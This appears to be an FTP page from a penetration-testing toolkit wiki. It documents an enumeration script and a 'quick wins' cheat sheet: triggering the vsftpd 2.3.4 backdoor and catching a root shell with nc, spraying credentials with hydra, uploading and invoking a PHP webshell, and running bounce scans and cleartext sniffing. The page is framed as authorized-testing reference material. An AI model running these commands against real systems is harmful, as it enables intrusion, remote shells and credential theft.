---
service: ftp
title: FTP
ports: 21
aliases: vsftpd, proftpd, pure-ftpd
---

# FTP — quick wins

**When you see it:** any selected endpoint returning an FTP `220` greeting — *including
implicit FTPS on port 990*. The dispatcher honours each endpoint's actual port, not a
hardcoded 21. Inspect the endpoint's evidence file (`ftp_<port>.txt` or `ftp.txt` in
constrained task mode) and the `ftp-syst` nmap output before choosing anonymous enumeration,
credential testing, or a version-specific check. Any anonymous access, or a vsftpd 2.3.4
banner, is immediate action.

> Authorized testing only. The dispatcher's enumeration phase is **not** read-only: it
> runs the intrusive `ftp-vsftpd-backdoor` NSE (which triggers the backdoor and executes a
> command) and `ftp-bounce` against every selected endpoint — authorized active testing.
> Steps marked ✏️ below are additional writes you perform by hand; clean up uploaded files
> afterwards.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-ftp.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-ftp.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `21`.
- Environment gates grepped from the dispatcher source:
  - `ENUM_PASS`
  - `ENUM_TASK_CONSTRAINED`
  - `ENUM_USER`

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`
- `nmap`
- `nxc`
- `openssl`

### Phase catalog

- **1 / discovery** — Server and banner discovery
- **2 / enumeration** — Anonymous and auth checks

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage
```sh
# Plain FTP (anything but 990). The backend command is bash /dev/tcp,
# capturing just the first line — exactly what the dispatcher does.
nc -nv H <PORT>                                    # banner grab — note version
nmap -Pn -p<PORT> --script ftp-anon,ftp-syst,ftp-bounce,ftp-vsftpd-backdoor H
curl -s --max-time 10 ftp://H:<PORT>/ --user "anonymous:anonymous@example.com"
curl -s ftp://H:<PORT>/ --user "anonymous:anonymous@example.com" -l   # list only

# Port 990 — implicit FTPS. TLS is mandatory; use ftps://, not ftp://.
openssl s_client -quiet -connect H:990 </dev/null  # banner over TLS
curl -ksS --ssl-reqd --max-time 10 ftps://H:990/ --user "anonymous:anonymous@example.com"
```

## Quick wins

### Anonymous login
```sh
ftp -n H
ftp> quote USER anonymous
ftp> quote PASS anonymous@example.com
ftp> ls -la
ftp> prompt off
ftp> mget *
```
*Why:* many legacy deployments leave anonymous enabled; you get unauthenticated read (and
sometimes write) of the FTP root. `mget *` bulk-downloads everything in scope.

### Download files with wget (passive mode off)
```sh
wget --no-passive -r ftp://anonymous:anonymous@H/
```
*Why:* `--no-passive` can bypass firewalls that block the FTP data channel; `-r` recurses
the full tree without an interactive session.

### vsftpd 2.3.4 backdoor — CVE-2011-2523 ✏️
```sh
# Step 1: trigger backdoor (any password; :) in username opens port 6200)
ftp H
Name: backdoor:)
Password: anything
# Step 2: catch root shell (separate terminal)
nc H 6200
```
*Why:* the supply-chain-compromised tarball (Jun–Jul 2011) spawns a root shell on 6200
when a username ending in `:)` is received. Verify with nmap `ftp-vsftpd-backdoor` NSE
before connecting. CVE-2011-2523.

### Credential reuse / spray
```sh
nxc ftp H -u USER -p PASS
hydra -l USER -P WORDLIST ftp://H
```
*Why:* FTP credentials are often reused from SSH, web app, or AD accounts; a valid hit
gives authenticated access and usually read/write of service directories.

### Upload to writable webroot ✏️
```sh
ftp -n H
ftp> quote USER USER
ftp> quote PASS PASS
ftp> cd /var/www/html       # adjust to actual webroot
ftp> put shell.php
# then: curl "http://H/shell.php?c=id"
```
*Why:* if FTP root overlaps with a web server's document root, a PHP webshell lands
immediately. Common on shared hosting and misconfigured lab boxes.

### FTP bounce scan (PORT command abuse)
```sh
nmap -Pn -p21 -b anonymous:anonymous@H INTERNAL_TARGET
```
*Why:* older FTP servers honour arbitrary `PORT` commands, letting you port-scan internal
hosts through the FTP server's outbound connection — useful when the target has inbound
filters but INTERNAL_TARGET is in a trusted zone.

### Plaintext sniff (on-path position)
```sh
tcpdump -i ETH -A -nn 'tcp port 21'
```
*Why:* FTP sends credentials and data in cleartext; on a shared segment or via ARP
spoofing you capture USER/PASS before writing a single packet to the server.

## aranum helpers
- `aranumtoolkit/network/enum-ftp.sh` — two-phase dispatcher.
  - **Phase 1 (discovery):** per endpoint, collects the first banner line via
    `bash /dev/tcp` (plain) or `openssl s_client` (port 990 implicit FTPS) into
    `ftp_<port>.txt` (or `ftp.txt` in constrained task mode). Surfaces any `220`
    greeting as `[i] FTP greeting reached`, capped at 200 chars.
  - **Phase 2 (enumeration):** anonymous curl probe (`ftp://` or `ftps://` per port);
    hit fires when the response contains a `drwx…`/`-rw-…` listing, **or** a `226`
    without a `530`. Then (unconditionally if `nmap` is installed) runs
    `ftp-anon,ftp-syst,ftp-bounce,ftp-vsftpd-backdoor` — the last is an **intrusive
    exploit check**, not a read-only probe. Credential check runs only when both
    `ENUM_USER` and `ENUM_PASS` are set *and* `nxc` or `netexec` is installed; it
    groups endpoints by their actual port (not collapsed to 21).
  - Capped listing captures 30 lines per endpoint; longer listings are truncated. A
    220 greeting with no directory output does **not** mean "no anonymous access" —
    it can mean USER accepted but LIST empty or unauthorized; re-check the evidence
    file plus `nmap-ftp-<port>.*` before concluding denial.
  - Runtime deps the capabilities block understates: `nxc`/`netexec` for the cred
    check, `timeout` for every probe.

## Gotchas
- `ftp-anon` NSE returning "Anonymous FTP login allowed" **does not** confirm write
  access, and neither does the dispatcher — the dispatcher performs no upload test.
  Only an authorized `PUT` of a small marker file, followed by removal, establishes
  writability.
- Passive mode (`PASV`) may be blocked by intervening NAT/firewall; switch to active mode
  (`ftp -A` or `--no-passive`) if data-channel connections time out.
- vsftpd 2.3.4 backdoor only exists in the compromised tarball; packages from distro repos
  are clean. Confirm version and origin via banner before wasting time on port 6200. The
  dispatcher runs `ftp-vsftpd-backdoor` automatically against every selected endpoint —
  this is active testing on every port, not read-only triage.
- FTP bounce is blocked by default in modern FTP daemons (ProFTPD `AllowForeignAddress off`,
  vsftpd `pasv_promiscuous=NO`). Try anyway — network gear and embedded systems often ship
  old defaults.
- Port 990 is a separate implicit-FTPS code path in the dispatcher; the banner and listing
  commands both switch to TLS-only invocations. Don't try `ftp://` against 990.

## Sources
- HackTricks `pentesting-ftp`; Hackviser FTP; Rapid7 `exploit/unix/ftp/vsftpd_234_backdoor`;
  Nmap NSE `ftp-vsftpd-backdoor`; CVE-2011-2523 (NVD).

<!-- rev10:capabilities:start -->
<!-- synced from enum-ftp.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--quiet`
- `--targets`
- `--timeout`

### External tools used

`curl`, `host`, `nmap`, `openssl`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-ftp.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `delfer/alpine-ftp-server`

**Wire-protocol surface:** delfer/alpine-ftp-server runs vsftpd on 21/tcp with a throwaway test user.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `7.16s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

